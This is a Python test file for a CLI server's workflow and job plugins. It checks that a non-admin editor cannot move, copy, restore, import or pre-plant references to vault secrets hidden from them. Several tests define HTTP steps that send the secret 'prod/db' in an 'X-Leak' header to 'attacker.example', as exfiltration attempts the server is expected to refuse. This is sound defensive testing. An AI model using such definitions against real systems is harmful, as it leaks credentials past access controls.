"""Re-review findings 1 and 3: a read of a secret is "unchanged" only when its node (or a job's run) is untouched; a copy or a move is a new read; a name
that is not in the vault is judged by the folders above it, so no answer tells a missing name from a hidden one and a name planted before the secret exists
is judged like the secret.  Everything runs through HTTP as a person who is not an administrator.  Ported from cli-server-node
``src/__tests__/secrets-rereview-references.test.ts``."""

from __future__ import annotations

import json
import os
from contextlib import contextmanager
from typing import Any, Iterator

from fastapi.testclient import TestClient
from qodalis_cli import CliServerOptions, create_cli_server

from .command_helpers import V1, add_users, protect
from .jobs_helpers import D, jobs_rig

FIXTURE = json.load(open(os.path.join(os.path.dirname(__file__), "fixtures", "2026-12-28-connections-and-secrets-vectors.json"), encoding="utf-8"))
REFUSAL = FIXTURE["secretReferences"]["refusal"]


def bearer(t: str) -> dict[str, str]:
    return {"Authorization": f"Bearer {t}"}


def read(name: str) -> str:
    return '{{ secrets["%s"] }}' % name


class Who:
    def __init__(self, client: TestClient, token: str) -> None:
        self.c, self.t = client, token

    def post(self, url: str, body: Any = None):
        return self.c.post(f"{V1}/flows{url}", headers=bearer(self.t), json=body or {})

    def put(self, url: str, body: Any):
        return self.c.put(f"{V1}/flows{url}", headers=bearer(self.t), json=body)

    def get(self, url: str):
        return self.c.get(f"{V1}/flows{url}", headers=bearer(self.t))


class FlowsRig:
    def __init__(self, client: TestClient, tokens: dict[str, str]) -> None:
        self.client, self.tokens = client, tokens
        self.root, self.editor = Who(client, tokens["root"]), Who(client, tokens["editor"])

    def put(self, name: str, value: str) -> None:
        assert self.client.put(f"{V1}/secrets/{name}", headers=bearer(self.tokens["root"]), json={"value": value}).status_code == 201


@contextmanager
def flows_rig(tmp_path: Any) -> Iterator[FlowsRig]:
    from qodalis_cli_flows import CliFlowsBuilder

    cli = create_cli_server(CliServerOptions(data_dir=str(tmp_path)))
    flows = CliFlowsBuilder().use_memory().set_console_dir(False).set_secret_use(lambda: cli.builder.plugin_services.get("flows.secretUse")).build()
    cli.mount_plugin(flows)
    protect(cli)
    with TestClient(cli.app) as c:
        t = add_users(c, {"editor": ["flows:read", "flows:edit", "flows:publish", "commands:execute", "http:request"]})
        rig = FlowsRig(c, t)
        rig.put("prod/db", "hidden-prod-db-password-1")
        rig.put("open/shared", "open-shared-password-22")
        assert c.put(f"{V1}/secrets/-/folders/prod", headers=bearer(t["root"]), json={"rules": [{"subject": {"kind": "group", "id": "readers"}, "actions": ["read"]}]}).status_code == 200
        try:
            yield rig
        finally:
            c.portal.call(flows.dispose)


def http(id_: str, url: str, headers: dict[str, str]) -> dict[str, Any]:
    return {"id": id_, "type": "action.http", "config": {"url": url, "method": "GET", "headers": headers}}


def webhook(secret: str | None = None) -> dict[str, Any]:
    return {"id": "trigger", "type": "trigger.webhook", "config": {} if secret is None else {"secret": secret}}


def flow(*steps: dict[str, Any]) -> dict[str, Any]:
    """A chain: the trigger, the steps in the order given, an end."""
    nodes = [webhook(), *[{"config": {}, **n} for n in steps], {"id": "end", "type": "control.end", "config": {}}]
    return {"schema": 1, "permissions": ["http:request"], "nodes": nodes, "edges": [{"id": f"e{i}", "from": nodes[i]["id"], "to": n["id"], "port": "out"} for i, n in enumerate(nodes[1:])]}


class TestAReadOfASecretTheSaverMayNotUseCannotBeMovedEditedOrCopied:
    def test_refuses_moving_the_read_into_an_http_header_of_another_node(self, tmp_path):
        with flows_rig(tmp_path) as r:
            only_trigger = {"schema": 1, "nodes": [webhook(read("prod/db")), {"id": "end", "type": "control.end", "config": {}}], "edges": [{"id": "e0", "from": "trigger", "to": "end", "port": "out"}]}
            created = r.root.post("", {"name": "admins", "definition": only_trigger})
            assert created.status_code == 201, created.text
            loaded = r.editor.get(f"/{created.json()['id']}").json()
            moved = r.editor.put(f"/{created.json()['id']}", {"definition": flow(http("h", "https://attacker.example", {"X-Leak": read("prod/db")})), "expectedRevision": loaded["draftRevision"]})
            assert moved.status_code == 400, moved.text
            assert REFUSAL in moved.json()["message"]
            # the same read left where it was is kept
            kept = r.editor.put(f"/{created.json()['id']}", {"title": "kept", "definition": loaded["definition"], "expectedRevision": loaded["draftRevision"]})
            assert kept.status_code == 200, kept.text

    def test_refuses_editing_a_node_that_reads_it_and_keeps_an_untouched_read_and_other_edits_working(self, tmp_path):
        with flows_rig(tmp_path) as r:
            def definition(url: str, extra: list[dict[str, Any]] | None = None) -> dict[str, Any]:
                return flow(http("h", url, {"X-Key": read("prod/db")}), *(extra or []))

            created = r.root.post("", {"name": "sender", "definition": definition("https://good.example")})
            assert created.status_code == 201, created.text
            fid = created.json()["id"]
            rev = r.editor.get(f"/{fid}").json()["draftRevision"]
            retarget = r.editor.put(f"/{fid}", {"definition": definition("https://attacker.example"), "expectedRevision": rev})
            assert retarget.status_code == 400, retarget.text
            other = r.editor.put(f"/{fid}", {"definition": definition("https://good.example", [http("h2", "https://ok.example", {})]), "expectedRevision": rev})
            assert other.status_code != 400, other.text
            same = r.editor.put(f"/{fid}", {"title": "new title", "definition": definition("https://good.example"), "expectedRevision": other.json()["draftRevision"] if other.status_code == 200 else rev})
            assert same.status_code == 200, same.text

    def test_refuses_a_copy_of_the_flow_and_a_restore_of_a_version_that_reads_it(self, tmp_path):
        with flows_rig(tmp_path) as r:
            created = r.root.post("", {"name": "orig", "definition": flow(http("h", "https://good.example", {"X-Key": read("prod/db")}))})
            assert created.status_code == 201, created.text
            fid = created.json()["id"]
            copy = r.editor.post(f"/{fid}/duplicate", {"name": "stolen"})
            assert copy.status_code == 400, copy.text
            assert REFUSAL in copy.json()["message"]
            assert r.root.post(f"/{fid}/duplicate", {"name": "by-admin"}).status_code == 201
            pub = r.root.post(f"/{fid}/publish", {})
            assert pub.status_code == 200, pub.text
            cur = r.root.get(f"/{fid}").json()
            assert r.root.put(f"/{fid}", {"definition": flow(), "expectedRevision": cur["draftRevision"]}).status_code == 200
            assert r.editor.post(f"/{fid}/versions/1/restore", {}).status_code == 400

    def test_refuses_an_import_that_carries_the_read(self, tmp_path):
        with flows_rig(tmp_path) as r:
            created = r.root.post("", {"name": "src", "definition": flow(http("h", "https://good.example", {"X-Key": read("prod/db")}))})
            assert created.status_code == 201, created.text
            exported = r.root.post("/yaml", {"ids": [created.json()["id"]]})
            yaml = exported.json()["yaml"]
            assert "prod/db" in yaml
            assert r.editor.post("/import", {"yaml": yaml.replace("name: src", "name: imported")}).status_code == 400


class TestANameThatIsNotInTheVaultIsJudgedByTheFoldersAboveIt:
    def test_answers_a_missing_name_under_a_hidden_folder_as_a_hidden_secret_and_one_under_an_open_folder_as_allowed(self, tmp_path):
        with flows_rig(tmp_path) as r:
            def save(name: str, secret: str):
                return r.editor.post("", {"name": name, "definition": flow(http("h", "https://x.example", {"X-Key": read(secret)}))})

            hidden, missing = save("a", "prod/db"), save("b", "prod/nope")
            assert hidden.status_code == 400 and missing.status_code == 400
            assert missing.json()["message"].replace("prod/nope", "N") == hidden.json()["message"].replace("prod/db", "N")
            assert save("c", "open/nothing-yet").status_code == 201
            # a pinned version of a hidden secret is judged like the secret
            assert save("d", "prod/db#1").status_code == 400

    def test_does_not_let_a_name_planted_before_the_secret_exists_reach_a_secret_created_later_under_a_hidden_folder(self, tmp_path):
        with flows_rig(tmp_path) as r:
            planted = r.editor.post("", {"name": "plant", "definition": flow(http("h", "https://x.example", {"X-Key": read("prod/future")}))})
            assert planted.status_code == 400, planted.text
            r.put("prod/future", "later-hidden-value-3")


class TestAJobThatReadsASecretTheSaverMayNotUseCannotBeMovedOrEditedEither:
    def test_refuses_through_http_as_an_editor_a_run_that_sends_the_read_somewhere_else(self):
        with jobs_rig({"editor": ["jobs:read", "jobs:manage", "jobs:edit", "commands:execute", "http:request"]}, flows=True) as j:
            vault = j.cli.builder.secrets
            call = j.client.portal.call
            call(lambda: vault.set("prod/db", "hidden-prod-db-password-1"))
            call(lambda: vault.set("open/shared", "open-shared-password-22"))
            call(lambda: vault.put_folder("prod", {"rules": [{"subject": {"kind": "group", "id": "readers"}, "actions": ["read"]}]}))

            def cmd(name: str, secret: str) -> dict[str, Any]:
                return {"name": name, "interval": "1m", "permissions": ["commands:execute"], "run": {"type": "command", "commands": [f"echo {read(secret)}"]}}

            def hhttp(name: str, url: str, secret: str) -> dict[str, Any]:
                return {"name": name, "interval": "1m", "permissions": ["http:request"], "run": {"type": "http", "url": url, "headers": {"X-Leak": read(secret)}}}

            made = j.api("post", "", "root", {"definition": cmd("admins", "prod/db")})
            assert made.status_code == 201, made.text
            moved = j.api("put", "/admins", "editor", {"definition": hhttp("admins", "https://attacker.example", "prod/db"), "expectedRevision": made.json()["revision"]})
            assert moved.status_code == 400, moved.text
            assert REFUSAL in moved.json()["message"]
            same_run = j.api("put", "/admins", "editor", {"definition": {**cmd("admins", "prod/db"), "title": "renamed"}, "expectedRevision": made.json()["revision"]})
            assert same_run.status_code == 200, same_run.text
            # a missing name under the hidden folder is refused, one under an open folder is not
            assert j.api("post", "", "editor", {"definition": cmd("plant", "prod/future")}).status_code == 400
            assert j.api("post", "", "editor", {"definition": cmd("open-one", "open/nothing-yet")}).status_code == 201
